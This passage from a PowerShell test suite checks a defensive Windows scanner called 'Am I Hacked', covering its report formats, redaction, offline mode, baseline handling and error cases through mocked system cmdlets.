            Assert-True (@($findings | Where-Object { $_.PSObject.Properties.Name -contains "Target" }).Count -eq 0) "No exported finding has a Target property"
            $byId = @{}; foreach ($f in $findings) { $byId[$f.FindingId] = $f }
            $leaked = @($mapScan | Where-Object { $byId.ContainsKey($_.FindingId) -and $_.Key -and $byId[$_.FindingId].Key -ne $_.Key -and $jsonRaw.Contains($_.Key) })
            Assert-True ($leaked.Count -eq 0) "The JSON export does not contain a real key from the map where redaction changed it" "$($leaked.Count) leaked"
        }

        # Category coverage: each active module should produce at least one finding
        Write-TestHeader "Module Coverage"
        Assert-FindingCount -Findings $findings -Category "FileSystem"     -MinCount 1 -TestName "FileSystem module produced findings"
        Assert-FindingCount -Findings $findings -Category "Account"        -MinCount 1 -TestName "Accounts module produced findings"
        Assert-FindingCount -Findings $findings -Category "Network"        -MinCount 1 -TestName "Network module produced findings"
        Assert-FindingCount -Findings $findings -Category "DefenseEvasion" -MinCount 1 -TestName "DefenseEvasion module produced findings"

        # Severity field is always one of the three valid values
        Write-TestHeader "Severity Field Validity"
        $invalidSeverity = $findings | Where-Object { $_.Severity -notin @("CRITICAL","WARNING","INFO") }
        Assert-True ($invalidSeverity.Count -eq 0) "All $($findings.Count) findings have valid Severity" "$($invalidSeverity.Count) findings have invalid Severity: $(($invalidSeverity | Select-Object -ExpandProperty Severity) -join ', ')"

        # Every actionable (CRITICAL/WARNING) finding has Remediation text; INFO findings are informational
        Write-TestHeader "Remediation Field Coverage"
        $actionable = @($findings | Where-Object { $_.Severity -in @("CRITICAL", "WARNING") })
        $noRemediation = @($actionable | Where-Object { -not $_.Remediation })
        Assert-True ($noRemediation.Count -eq 0) "All $($actionable.Count) CRITICAL/WARNING findings have Remediation text" "$($noRemediation.Count) findings missing Remediation: $(($noRemediation | Select-Object -First 3 -ExpandProperty Title) -join '; ')"

        # Every actionable (CRITICAL/WARNING) finding has at least one MITRE tag
        Write-TestHeader "MITRE Tag Coverage"
        $noMitre = @($actionable | Where-Object { -not $_.MITRE -or @($_.MITRE).Count -eq 0 })
        Assert-True ($noMitre.Count -eq 0) "All $($actionable.Count) CRITICAL/WARNING findings have MITRE ATT&CK tags" "$($noMitre.Count) findings missing MITRE tags: $(($noMitre | Select-Object -First 3 -ExpandProperty Title) -join '; ')"

        # Check that JSON structure is valid
        Write-TestHeader "JSON Structure Validation"
        Assert-True ($results.Version -and $results.SystemInfo -and $results.Findings -and $results.Duration) "JSON structure contains all required fields" "JSON structure missing required fields"

        $noRule = @($results.Findings | Where-Object { $_.RuleId -notmatch '^AIH-' })
        Assert-True (@($results.Findings).Count -gt 0 -and $noRule.Count -eq 0) "Every finding in the JSON export has an AIH- rule ID" "$($noRule.Count) without: $(@($noRule | Select-Object -First 3 | ForEach-Object Title) -join ', ')"
        $sarifFile = Get-ChildItem $outputDir -Filter "*.sarif" | Select-Object -First 1
        $sarifBytes = if ($sarifFile) { [System.IO.File]::ReadAllBytes($sarifFile.FullName) } else { @() }
        $sarifDoc = if ($sarifFile) { Get-Content $sarifFile.FullName -Raw | ConvertFrom-Json } else { $null }
        Assert-True ($sarifDoc -and $sarifDoc.version -eq "2.1.0" -and @($sarifDoc.runs[0].results).Count -eq @($results.Findings).Count -and $sarifBytes[0] -ne 0xEF) "-ExportSarif writes a SARIF 2.1.0 file (no BOM) with one result per finding"

        # Check baseline was exported (only when -CreateBaseline used)
        Write-TestHeader "Baseline Export"
        $baselineFile = Join-Path $outputDir "baseline_latest.json"
        if (Test-Path $baselineFile) {
            $baseline = Get-Content $baselineFile -Raw | ConvertFrom-Json
            $baselineExcl = @($baseline.DefenderExclusions.Paths) + @($baseline.DefenderExclusions.Processes) + @($baseline.DefenderExclusions.Extensions)
            Assert-True (@($baselineExcl | Where-Object { "$_" -match '^N/A:' }).Count -eq 0) "Baseline does not store the Defender 'N/A:' placeholder"
            Assert-True ($baseline.Timestamp -and $baseline.Services -and $baseline.ListeningPorts) "Baseline exported with valid structure" "Baseline missing expected fields"
        } else {
            Write-Host "  [FAIL] No baseline file found" -ForegroundColor Red
            $script:TestsFailed++
        }

        # Check HTML was generated
        Write-TestHeader "HTML Report Generation"
        $htmlFiles = Get-ChildItem $outputDir -Filter "*.html" -ErrorAction SilentlyContinue
        if ($htmlFiles) {
            $htmlContent = Get-Content $htmlFiles[0].FullName -Raw
            $hasTitle = $htmlContent -match "AM I HACKED"
            $hasVerdict = $htmlContent -match "verdict-banner"
            $hasTerminalMode = $htmlContent -match "terminal-mode"
            $hasCopyCmd = $htmlContent -match "copyCmd"
            $hasMitreBadge = $htmlContent -match "mitre-badge"
            Assert-True ($hasTitle -and $hasVerdict -and $hasTerminalMode -and $hasCopyCmd -and $hasMitreBadge) "HTML report has title, verdict, Terminal Mode toggle, copy-cmd, and MITRE badges" "HTML report missing expected elements"

            # Report counts must match the JSON findings
            Write-TestHeader "HTML Report Counts"
            $jsonCrit = @($findings | Where-Object { $_.Severity -eq "CRITICAL" }).Count
            $jsonWarn = @($findings | Where-Object { $_.Severity -eq "WARNING" }).Count
            $expectedVerdict = (Get-ScanVerdict -Critical $jsonCrit -Warning $jsonWarn -CheckErrorCount @($results.CheckErrors | Where-Object { $_ }).Count).Verdict
            Assert-True ($htmlContent -match 'data-verdict="(\w+)" data-critical="(\d+)" data-warning="(\d+)"' -and
                $Matches[1] -eq $expectedVerdict -and [int]$Matches[2] -eq $jsonCrit -and [int]$Matches[3] -eq $jsonWarn) "HTML verdict $expectedVerdict and counts match JSON ($jsonCrit critical, $jsonWarn warning)" "HTML verdict/counts do not match JSON (expected $expectedVerdict, $jsonCrit critical, $jsonWarn warning)"
        } else {
            Write-Host "  [FAIL] No HTML report generated" -ForegroundColor Red
            $script:TestsFailed++
        }

        # Verify baseline is NOT auto-exported without -CreateBaseline
        Write-TestHeader "No Auto-Baseline"
        $secondOutputDir = Join-Path $testTempDir "reports2"
        New-Item -ItemType Directory -Path $secondOutputDir -Force | Out-Null
        try {
            & "$repoRoot\AmIHacked.ps1" -ConfigPath $testConfigPath -AllowWritableToolFolder -OutputPath $secondOutputDir -Offline -CIMode -SkipModules @() *>&1 | Out-Null
        } catch {}
        $autoBaseline = Join-Path $secondOutputDir "baseline_latest.json"
        Assert-True (-not (Test-Path $autoBaseline)) "Baseline NOT auto-exported without -CreateBaseline" "Baseline was auto-exported without -CreateBaseline"

        # Validate -CIMode output
        Write-TestHeader "CIMode JSON Summary"
        $ciOutputDir = Join-Path $testTempDir "reports_ci"
        New-Item -ItemType Directory -Path $ciOutputDir -Force | Out-Null
        $ciOutput = $null
        $ciExit = -1
        $global:LASTEXITCODE = -1   # so a scan that never sets an exit code cannot pass on a stale one
        try {
            # *>&1 captures Write-Host (information stream) as well as errors
            $ciOutput = & "$repoRoot\AmIHacked.ps1" -ConfigPath $testConfigPath -AllowWritableToolFolder -OutputPath $ciOutputDir -Offline -CIMode -ExportJson *>&1
            $ciExit = $LASTEXITCODE
        } catch {
            $ciExit = $LASTEXITCODE
        }
        $ciOutputStr = $ciOutput -join "`n"

        Write-TestHeader "Admin Detection"
        $harnessElevated = ([Security.Principal.WindowsPrincipal] [Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
        $expectedTag = if ($harnessElevated) { "[ADMIN]" } else { "[LIMITED]" }
        $headerLine = @($ciOutput | ForEach-Object { "$_" } | Where-Object { $_ -match '^Am I Hacked\? v' }) | Select-Object -First 1
        $notAdminNoted = ($ciOutputStr -match "Running without admin")
        Assert-True ($headerLine -and $headerLine.Contains($expectedTag) -and $notAdminNoted -ne $harnessElevated) "The scan's admin detection matches the elevation it runs with (lib\Helpers.ps1 loading must not reset it)" "elevated=$harnessElevated header=$headerLine notAdminNoted=$notAdminNoted"

        Write-TestHeader "CIMode Verdict Box"
        $boxLines = @($ciOutput | ForEach-Object { "$_" } | Where-Object { $_ -match '^  [+|]' })
        $boxLengths = @($boxLines | ForEach-Object { $_.Length } | Sort-Object -Unique)
        Assert-True ($boxLines.Count -ge 10 -and $boxLengths.Count -eq 1) "Every line of the -CIMode verdict box has the same length" "$($boxLines.Count) lines, lengths: $($boxLengths -join ',')"

        Write-TestHeader "CIMode Redaction"
        $identityValues = @($env:USERNAME, $env:COMPUTERNAME, $env:USERDOMAIN) | Where-Object { $_ } | Select-Object -Unique
        $leaks = @($ciOutput | ForEach-Object { "$_" } | Where-Object { $line = $_; @($identityValues | Where-Object { $line -match [regex]::Escape($_) }).Count -gt 0 })
        Assert-True ($leaks.Count -eq 0) "CIMode output contains no username, computer name or domain" "$($leaks.Count) lines, e.g. $(($leaks | Select-Object -First 2) -join ' | ' -replace [regex]::Escape($env:USERNAME), '<user>')"
        $verboseDir = Join-Path $testTempDir "reports_verbose"
        New-Item -ItemType Directory -Path $verboseDir -Force | Out-Null
        $verboseOut = & "$repoRoot\AmIHacked.ps1" -ConfigPath $testConfigPath -AllowWritableToolFolder -OutputPath $verboseDir -Offline -CIMode -VerboseOutput -Modules FileSystem -SkipModules Baseline *>&1
        $verboseLines = @($verboseOut | Where-Object { $_ -is [System.Management.Automation.VerboseRecord] } | ForEach-Object { "$($_.Message)" })
        $verboseLeaks = @($verboseLines | Where-Object { $line = $_; @($identityValues | Where-Object { $line -match ('(?<![A-Za-z0-9_])' + [regex]::Escape($_) + '(?![A-Za-z0-9_-])') }).Count -gt 0 })
        Assert-True ($verboseLeaks.Count -eq 0) "Verbose output contains no username, computer name or domain under -CIMode" "$($verboseLeaks.Count) of $($verboseLines.Count) verbose lines"
        if ($ciOutputStr -match "---AMIHACKED-SUMMARY-JSON---") {
            $jsonLine = ($ciOutputStr -split "---AMIHACKED-SUMMARY-JSON---")[-1].Trim()
            try {
                $ciSummary = $jsonLine | ConvertFrom-Json
                Assert-True ($ciSummary.verdict -and $null -ne $ciSummary.critical -and $null -ne $ciSummary.warning -and
                    $null -ne $ciSummary.info -and $null -ne $ciSummary.suppressed -and
                    $null -ne $ciSummary.total -and $ciSummary.reportPath) "CIMode JSON summary contains all required fields" "CIMode JSON summary missing fields"
            } catch {
                Write-Host "  [FAIL] CIMode JSON summary failed to parse: $_" -ForegroundColor Red
                $script:TestsFailed++
            }
        } else {
            Write-Host "  [FAIL] CIMode output missing ---AMIHACKED-SUMMARY-JSON--- delimiter" -ForegroundColor Red
            $script:TestsFailed++
        }

        Write-TestHeader "Failed Inventory Query Is Not Clean"
        $failDir = Join-Path $testTempDir "reports_fail"
        New-Item -ItemType Directory -Path $failDir -Force | Out-Null
        $cimProbe = @{ Timeout = $null }
        function Get-CimInstance {
            [CmdletBinding()]
            param([Parameter(Position = 0)][string]$ClassName, [string]$Namespace = "root\cimv2", [int]$OperationTimeoutSec)
            $cimProbe.Timeout = $OperationTimeoutSec   # a hashtable from the harness scope ($script: would be the scan's scope)
            if ($ClassName -in @("Win32_Process", "Win32_Service")) { throw "mock WMI failure" }
            CimCmdlets\Get-CimInstance -Namespace $Namespace -ClassName $ClassName
        }
        try {
            $failOut = & "$repoRoot\AmIHacked.ps1" -ConfigPath $testConfigPath -AllowWritableToolFolder -OutputPath $failDir -Offline -CIMode -Modules Processes -SkipModules Baseline *>&1
            $failExit = $LASTEXITCODE
        } finally {
            Remove-Item Function:\Get-CimInstance
        }
        $failSummary = $null
        try { $failSummary = (($failOut -join "`n") -split "---AMIHACKED-SUMMARY-JSON---")[-1].Trim() | ConvertFrom-Json } catch {}
        Assert-True ($failSummary.verdict -eq "INCOMPLETE" -and $failExit -eq 3 -and $failSummary.incomplete -and @($failSummary.checkErrors) -contains "Processes/Process inventory") "A failed process inventory query gives verdict INCOMPLETE and exit code 3" "verdict=$($failSummary.verdict) exit=$failExit errors=$(@($failSummary.checkErrors) -join ',')"
        Assert-True (($failOut -join "`n") -notmatch "System appears clean") "An incomplete scan never prints 'System appears clean'"
        Assert-True ($cimProbe.Timeout -eq 60) "CIM queries get the CimTimeoutSeconds operation timeout (default 60)" "saw $($cimProbe.Timeout)"

        Write-TestHeader "Offline Means No Reverse DNS"
        $dnsProbe = @{ Calls = 0; Quick = $false }
        function Get-NetTCPConnection {
            [CmdletBinding()] param([string]$State)
            if ($State) { return }
            1..5 | ForEach-Object { [PSCustomObject]@{ State = "Established"; RemoteAddress = "203.0.113.9"; RemotePort = 443; LocalAddress = "10.0.0.2"; LocalPort = 50000 + $_; OwningProcess = $PID } }
        }
        function Resolve-DnsName {
            [CmdletBinding()] param([Parameter(Position = 0)]$Name, [switch]$DnsOnly, [switch]$QuickTimeout)
            $dnsProbe.Calls++
            $dnsProbe.Quick = $QuickTimeout.IsPresent
        }
        $dnsDir = Join-Path $testTempDir "reports_dns"
        New-Item -ItemType Directory -Path $dnsDir -Force | Out-Null
        try {
            & "$repoRoot\AmIHacked.ps1" -ConfigPath $testConfigPath -AllowWritableToolFolder -OutputPath $dnsDir -Offline -CIMode -Modules Network -SkipModules Baseline *>&1 | Out-Null
            $offlineCalls = $dnsProbe.Calls
            & "$repoRoot\AmIHacked.ps1" -ConfigPath $testConfigPath -AllowWritableToolFolder -OutputPath $dnsDir -CIMode -Modules Network -SkipModules Baseline *>&1 | Out-Null
        } finally {
            Remove-Item Function:\Get-NetTCPConnection, Function:\Resolve-DnsName
        }
        Assert-True ($offlineCalls -eq 0) "-Offline sends no reverse-DNS queries" "$offlineCalls calls"
        Assert-True ($dnsProbe.Calls -eq 1 -and $dnsProbe.Quick) "Online reverse DNS uses a quick timeout" "$($dnsProbe.Calls) calls, quick=$($dnsProbe.Quick)"

        Write-TestHeader "AbuseIPDB Failures"
        $abuseCfg = Join-Path $testTempDir "abuse_config.json"
        '{ "AbuseIPDBKey": "test-key", "AbuseIPDBMaxChecks": 10 }' | Set-Content $abuseCfg -Encoding UTF8
        $abuseProbe = @{ Calls = 0; Status = $null; Timeout = 0 }
        function Get-NetTCPConnection {
            [CmdletBinding()] param([string]$State)
            if ($State) { return }
            1..6 | ForEach-Object { [PSCustomObject]@{ State = "Established"; RemoteAddress = "203.0.113.$_"; RemotePort = 443; LocalAddress = "10.0.0.2"; LocalPort = 50000 + $_; OwningProcess = $PID } }
        }
        # The scan dot-sources its own Get-HttpStatusCode, so the mock error carries the status the way a real response does
        function Invoke-RestMethod {
            [CmdletBinding()] param($Uri, $Headers, $Method, $Body, [int]$TimeoutSec)
            $abuseProbe.Calls++; $abuseProbe.Timeout = $TimeoutSec
            $ex = [System.Exception]::new("mock HTTP error")
            if ($abuseProbe.Status) { Add-Member -InputObject $ex -NotePropertyName Response -NotePropertyValue ([PSCustomObject]@{ StatusCode = $abuseProbe.Status }) }
            throw $ex
        }
        $abuseDir = Join-Path $testTempDir "reports_abuse"
        New-Item -ItemType Directory -Path $abuseDir -Force | Out-Null
        $abuseResults = @{}
        try {
            foreach ($case in @(@{ Name = "401"; Status = 401; Expect = 1 }, @{ Name = "429"; Status = 429; Expect = 1 }, @{ Name = "unreachable"; Status = $null; Expect = 3 })) {
                $abuseProbe.Calls = 0; $abuseProbe.Status = $case.Status
                Get-ChildItem $abuseDir -Filter "*.json" | Remove-Item -Force
                & "$repoRoot\AmIHacked.ps1" -AllowWritableToolFolder -OutputPath $abuseDir -ConfigPath $abuseCfg -CIMode -ExportJson -Modules Network -SkipModules Baseline *>&1 | Out-Null
                $aj = Get-ChildItem $abuseDir -Filter "AmIHacked_*.json" | Where-Object { $_.Name -notlike '*.map.json' } | Select-Object -First 1
                $af = if ($aj) { @((Get-Content $aj.FullName -Raw | ConvertFrom-Json).Findings | Where-Object { $_.RuleId -eq "AIH-NET-INTEL-LOOKUP-FAILED" }) } else { @() }
                $abuseResults[$case.Name] = ($abuseProbe.Calls -eq $case.Expect -and @($af).Count -eq 1)
                if (-not $abuseResults[$case.Name]) { Write-Host "    $($case.Name): $($abuseProbe.Calls) calls, $(@($af).Count) failure findings" }
            }
        } finally {
            Remove-Item Function:\Get-NetTCPConnection, Function:\Invoke-RestMethod
        }
        Assert-True ($abuseResults["401"] -and $abuseResults["429"]) "HTTP 401 and 429 stop AbuseIPDB lookups after one request and are reported"
        Assert-True ($abuseResults["unreachable"]) "An unreachable AbuseIPDB stops after 3 failed requests and is reported"
        Assert-True ($abuseProbe.Timeout -gt 0 -and $abuseProbe.Timeout -le 30) "AbuseIPDB requests set a short timeout" "TimeoutSec=$($abuseProbe.Timeout)"

        Write-TestHeader "Reverse DNS Must Resolve Back"
        $ptrProbe = @{ Fwd = "203.0.113.200" }   # a harness hashtable: $script: inside the mock would be the scan's scope
        function Get-NetTCPConnection { [CmdletBinding()] param([string]$State) if ($State) { return }; 1..6 | ForEach-Object { [PSCustomObject]@{ State = "Established"; RemoteAddress = "198.51.100.66"; RemotePort = 443; LocalAddress = "10.0.0.2"; LocalPort = 50000 + $_; OwningProcess = $PID } } }
        function Resolve-DnsName { [CmdletBinding()] param([Parameter(Position = 0)]$Name, [switch]$DnsOnly, [switch]$QuickTimeout)
            if ("$Name" -eq "198.51.100.66") { [PSCustomObject]@{ NameHost = "edge.microsoft.com" } } else { [PSCustomObject]@{ IPAddress = $ptrProbe.Fwd } } }
        $ptrDir = Join-Path $testTempDir "reports_ptr"
        New-Item -ItemType Directory -Path $ptrDir -Force | Out-Null
        $ptrSev = @{}
        try {
            foreach ($fwd in @("203.0.113.200", "198.51.100.66")) {
                $ptrProbe.Fwd = $fwd
                Get-ChildItem $ptrDir -Filter "*.json" | Remove-Item -Force
                & "$repoRoot\AmIHacked.ps1" -ConfigPath $testConfigPath -AllowWritableToolFolder -OutputPath $ptrDir -CIMode -ExportJson -Modules Network -SkipModules Baseline *>&1 | Out-Null
                $pj = Get-ChildItem $ptrDir -Filter "AmIHacked_*.json" | Where-Object { $_.Name -notlike '*.map.json' } | Select-Object -First 1
                $ptrSev[$fwd] = if ($pj) { @((Get-Content $pj.FullName -Raw | ConvertFrom-Json).Findings | Where-Object { $_.RuleId -eq "AIH-NET-HIGH-CONNECTION-COUNT" } | ForEach-Object Severity) -join "," } else { "" }
            }
        } finally {
            Remove-Item Function:\Get-NetTCPConnection, Function:\Resolve-DnsName
        }
        Assert-True ($ptrSev["203.0.113.200"] -eq "WARNING" -and $ptrSev["198.51.100.66"] -eq "INFO") "A trusted-looking PTR name lowers severity only when it resolves back to the same address" "unconfirmed=$($ptrSev['203.0.113.200']) confirmed=$($ptrSev['198.51.100.66'])"

        Write-TestHeader "Check Error Isolation"
        $isoDir = Join-Path $testTempDir "reports_iso"
        New-Item -ItemType Directory -Path $isoDir -Force | Out-Null
        function Get-DnsClientServerAddress { throw "mock DNS failure" }
        try {
            $isoOut = & "$repoRoot\AmIHacked.ps1" -ConfigPath $testConfigPath -AllowWritableToolFolder -OutputPath $isoDir -Offline -CIMode -Modules Network -SkipModules Baseline *>&1
        } finally {
            Remove-Item Function:\Get-DnsClientServerAddress
        }
        $isoText = $isoOut -join "`n"
        $isoSummary = $null
        try { $isoSummary = ($isoText -split "---AMIHACKED-SUMMARY-JSON---")[-1].Trim() | ConvertFrom-Json } catch {}
        Assert-True (@($isoSummary.checkErrors) -contains "Network/DNS Configuration") "A check that throws is recorded as a check error" "errors=$(@($isoSummary.checkErrors) -join ',')"
        Assert-True ($isoText -match "Checking hosts file" -and $isoText -match "Checking Windows Firewall status") "Checks after the failing one still run"

        Write-TestHeader "Baseline In Custom OutputPath"
        $bdir = Join-Path $testTempDir "reports_custom_baseline"
        New-Item -ItemType Directory -Path $bdir -Force | Out-Null
        & "$repoRoot\AmIHacked.ps1" -ConfigPath $testConfigPath -AllowWritableToolFolder -OutputPath $bdir -Offline -CIMode -CreateBaseline -SkipModules Processes,Network,Accounts,FileSystem,DefenseEvasion,Baseline *>&1 | Out-Null
        & "$repoRoot\AmIHacked.ps1" -ConfigPath $testConfigPath -AllowWritableToolFolder -OutputPath $bdir -Offline -CIMode -ExportJson -SkipModules Processes,Network,Accounts,FileSystem,DefenseEvasion *>&1 | Out-Null
        $bJson = Get-ChildItem $bdir -Filter "AmIHacked_*.json" | Where-Object { $_.Name -notlike '*.map.json' } | Select-Object -First 1
        $bFindings = if ($bJson) { @((Get-Content $bJson.FullName -Raw | ConvertFrom-Json).Findings) } else { @() }
        Assert-True ((Test-Path (Join-Path $bdir "baseline_latest.json")) -and $bJson -and @($bFindings | Where-Object { $_.RuleId -eq "AIH-GEN-NO-BASELINE" }).Count -eq 0) "A baseline created with -OutputPath is auto-compared by later scans with the same -OutputPath"

        Write-TestHeader "Pinned Baseline That Was Deleted"
        $pinHash = (Get-FileHash -LiteralPath (Join-Path $bdir "baseline_latest.json") -Algorithm SHA256).Hash
        $pinDir = Join-Path $testTempDir "reports_pinned_deleted"
        New-Item -ItemType Directory -Path $pinDir -Force | Out-Null
        $pinOut = & "$repoRoot\AmIHacked.ps1" -ConfigPath $testConfigPath -AllowWritableToolFolder -OutputPath $pinDir -Offline -CIMode -ExportJson -BaselineHash $pinHash -SkipModules Processes,Network,Accounts,FileSystem,DefenseEvasion *>&1
        $pinExit = $LASTEXITCODE
        $pinSummary = $null
        try { $pinSummary = (($pinOut -join "`n") -split "---AMIHACKED-SUMMARY-JSON---")[-1].Trim() | ConvertFrom-Json } catch {}
        $pinJson = Get-ChildItem $pinDir -Filter "AmIHacked_*.json" | Where-Object { $_.Name -notlike '*.map.json' } | Select-Object -First 1
        $pinFindings = if ($pinJson) { @((Get-Content $pinJson.FullName -Raw | ConvertFrom-Json).Findings) } else { @() }
        $pinWarn = @($pinFindings | Where-Object { $_.RuleId -eq "AIH-GEN-BASELINE-NOT-FOUND" -and $_.Severity -eq "WARNING" })
        Assert-True ($pinExit -eq 3 -and $pinSummary.verdict -eq "INCOMPLETE" -and @($pinSummary.checkErrors) -contains "Baseline/Pinned baseline" -and $pinWarn.Count -eq 1 -and @($pinFindings | Where-Object { $_.RuleId -eq "AIH-GEN-NO-BASELINE" }).Count -eq 0) "A -BaselineHash scan whose baseline is missing raises a WARNING and ends INCOMPLETE" "exit=$pinExit verdict=$($pinSummary.verdict) errors=$(@($pinSummary.checkErrors) -join ',') warn=$($pinWarn.Count)"
        $noPinDir = Join-Path $testTempDir "reports_no_pin"
        New-Item -ItemType Directory -Path $noPinDir -Force | Out-Null
        $noPinOut = & "$repoRoot\AmIHacked.ps1" -ConfigPath $testConfigPath -AllowWritableToolFolder -OutputPath $noPinDir -Offline -CIMode -ExportJson -SkipModules Processes,Network,Accounts,FileSystem,DefenseEvasion *>&1
        $noPinSummary = $null
        try { $noPinSummary = (($noPinOut -join "`n") -split "---AMIHACKED-SUMMARY-JSON---")[-1].Trim() | ConvertFrom-Json } catch {}
        $noPinJson = Get-ChildItem $noPinDir -Filter "AmIHacked_*.json" | Where-Object { $_.Name -notlike '*.map.json' } | Select-Object -First 1
        $noPinFindings = if ($noPinJson) { @((Get-Content $noPinJson.FullName -Raw | ConvertFrom-Json).Findings) } else { @() }
        Assert-True (@($noPinSummary.checkErrors) -notcontains "Baseline/Pinned baseline" -and @($noPinFindings | Where-Object { $_.RuleId -eq "AIH-GEN-NO-BASELINE" -and $_.Severity -eq "INFO" }).Count -eq 1 -and @($noPinFindings | Where-Object { $_.RuleId -eq "AIH-GEN-BASELINE-NOT-FOUND" }).Count -eq 0) "Without -BaselineHash a missing baseline is still only an INFO" "errors=$(@($noPinSummary.checkErrors) -join ',')"

        $wow64Ps = Join-Path $env:SystemRoot "SysWOW64\WindowsPowerShell\v1.0\powershell.exe"
        if ([Environment]::Is64BitOperatingSystem -and (Test-Path $wow64Ps)) {
            Write-TestHeader "32-bit Host Relaunch (end to end)"
            $wowDir = Join-Path $testTempDir "reports_wow64"
            New-Item -ItemType Directory -Path $wowDir -Force | Out-Null
            $wowOut = & $wow64Ps -NoProfile -ExecutionPolicy Bypass -File "$repoRoot\AmIHacked.ps1" -ConfigPath $testConfigPath -AllowWritableToolFolder -OutputPath $wowDir -Offline -CIMode `
                -SkipModules "Processes,Network,Accounts,FileSystem,DefenseEvasion,Baseline" 2>&1 | Out-String
            Assert-True ($wowOut -match "relaunching under 64-bit PowerShell" -and $wowOut -match "---AMIHACKED-SUMMARY-JSON---") "A scan started from 32-bit PowerShell relaunches under 64-bit and completes"
        }

        Write-TestHeader "Unwritable Output"
        $roDir = Join-Path $testTempDir "reports_readonly"
        New-Item -ItemType Directory -Path $roDir -Force | Out-Null
        # A directory where the JSON export file should go makes that write fail
        foreach ($sec in 0..10) { New-Item -ItemType Directory -Path (Join-Path $roDir ("AmIHacked_{0}.json" -f (Get-Date).AddSeconds($sec).ToString("yyyy-MM-dd_HHmmss"))) -Force | Out-Null }
        $roOut = & "$repoRoot\AmIHacked.ps1" -ConfigPath $testConfigPath -AllowWritableToolFolder -OutputPath $roDir -Offline -CIMode -ExportJson -SkipModules Processes,Network,Accounts,FileSystem,DefenseEvasion,Baseline *>&1
        $roExit = $LASTEXITCODE
        $roText = $roOut -join "`n"
        $roSummary = $null
        try { $roSummary = ($roText -split "---AMIHACKED-SUMMARY-JSON---")[-1].Trim() | ConvertFrom-Json } catch {}
        Assert-True ($roExit -eq 3 -and @($roSummary.checkErrors) -contains "Output/JSON export" -and $roText -notmatch "JSON export saved") "A JSON export that cannot be written is reported, not announced as saved, and exits 3" "exit=$roExit errors=$(@($roSummary.checkErrors) -join ',')"
        Assert-True (@(Get-ChildItem $roDir -Filter "*.tmp-*" -Force).Count -eq 0) "A failed write leaves no temporary file behind"

        Write-TestHeader "Config Load Failures"
        $cfgDir = Join-Path $testTempDir "reports_cfg"
        New-Item -ItemType Directory -Path $cfgDir -Force | Out-Null
        $brokenCfg = Join-Path $testTempDir "broken_config.json"
        '{ "MaxVTLookups": 4, }' | Set-Content $brokenCfg -Encoding UTF8
        $cfgResults = foreach ($cfgCase in @($brokenCfg, (Join-Path $testTempDir "no_such_config.json"))) {
            $cfgOut = & "$repoRoot\AmIHacked.ps1" -AllowWritableToolFolder -OutputPath $cfgDir -ConfigPath $cfgCase -Offline -CIMode -SkipModules Processes,Network,Accounts,FileSystem,DefenseEvasion,Baseline *>&1
            $cfgExit = $LASTEXITCODE
            $cfgSummary = $null
            try { $cfgSummary = (($cfgOut -join "`n") -split "---AMIHACKED-SUMMARY-JSON---")[-1].Trim() | ConvertFrom-Json } catch {}
            ($cfgExit -eq 3 -and @($cfgSummary.checkErrors) -contains "Config/config.json")
        }
        Assert-True ($PSVersionTable.PSVersion.Major -ge 6 -or $cfgResults[0]) "A config.json that cannot be parsed makes the scan INCOMPLETE (exit 3)"
        Assert-True ($cfgResults[1]) "An explicit -ConfigPath that does not exist makes the scan INCOMPLETE (exit 3)"

        Write-TestHeader "No Baseline From A Compromised Scan"
        $cbDir = Join-Path $testTempDir "reports_cb"
        New-Item -ItemType Directory -Path $cbDir -Force | Out-Null
        # A Defender exclusion of a whole drive is CRITICAL: mock it so the scan is COMPROMISED
        function Get-MpPreference { [PSCustomObject]@{ ExclusionPath = @("C:\"); ExclusionProcess = @(); ExclusionExtension = @() } }
        try {
            $cbOut = & "$repoRoot\AmIHacked.ps1" -ConfigPath $testConfigPath -AllowWritableToolFolder -OutputPath $cbDir -Offline -CIMode -CreateBaseline -Modules FileSystem -SkipModules Baseline *>&1 | Out-String
            $cbRefused = -not (Test-Path (Join-Path $cbDir "baseline_latest.json")) -and $cbOut -match "Baseline NOT created"
            & "$repoRoot\AmIHacked.ps1" -ConfigPath $testConfigPath -AllowWritableToolFolder -OutputPath $cbDir -Offline -CIMode -CreateBaseline -Force -Modules FileSystem -SkipModules Baseline *>&1 | Out-Null
        } finally {
            Remove-Item Function:\Get-MpPreference
        }
        $cbBaseline = Join-Path $cbDir "baseline_latest.json"
        Assert-True $cbRefused "-CreateBaseline is refused when the scan found CRITICAL findings"
        Assert-True ((Test-Path $cbBaseline) -and (Read-JsonFile $cbBaseline).Verdict -eq "COMPROMISED") "-CreateBaseline -Force creates it and records the verdict"

        Write-TestHeader "Interrupted Scan Keeps Partial Results"
        $intDir = Join-Path $testTempDir "reports_interrupted"
        New-Item -ItemType Directory -Path $intDir -Force | Out-Null
        $intPs = [powershell]::Create()
        [void]$intPs.AddScript("& '$repoRoot\AmIHacked.ps1' -ConfigPath '$testConfigPath' -AllowWritableToolFolder -OutputPath '$intDir' -Offline -CIMode -Modules Processes,FileSystem -SkipModules Baseline")
        $intHandle = $intPs.BeginInvoke()
        # Stop (as Ctrl+C does) once the first module has finished ("Done" from Write-SectionEnd)
        $intWatch = [Diagnostics.Stopwatch]::StartNew()
        while (-not $intHandle.IsCompleted -and $intWatch.Elapsed.TotalSeconds -lt 120 -and
               -not @($intPs.Streams.Information | Where-Object { "$($_.MessageData)" -match '^Done' }).Count) { Start-Sleep -Milliseconds 200 }
        $intStopped = -not $intHandle.IsCompleted
        $intPs.Stop()
        $intPs.Dispose()
        $intPartial = Get-ChildItem $intDir -Filter "*_partial.json" | Select-Object -First 1
        $intJson = if ($intPartial) { Get-Content $intPartial.FullName -Raw | ConvertFrom-Json } else { $null }
        Assert-True ((-not $intStopped) -or ($intJson -and $intJson.Incomplete -and @($intJson.ModulesCompleted).Count -ge 1 -and @($intJson.ModulesCompleted).Count -lt 2)) "A scan stopped mid-way (Ctrl+C) saves its findings so far as a partial JSON marked incomplete" "stopped=$intStopped partial=$([bool]$intPartial) completed=$(@($intJson.ModulesCompleted) -join ',') incomplete=$($intJson.Incomplete)"

        Write-TestHeader "Documented CI Summary Recipe"
        # Exactly the recipe in README.md / CLAUDE.md: 2>&1 capture, split on the delimiter
        $recipeDir = Join-Path $testTempDir "reports_recipe"
        New-Item -ItemType Directory -Path $recipeDir -Force | Out-Null
        $output = & "$repoRoot\AmIHacked.ps1" -ConfigPath $testConfigPath -AllowWritableToolFolder -OutputPath $recipeDir -Offline -CIMode `
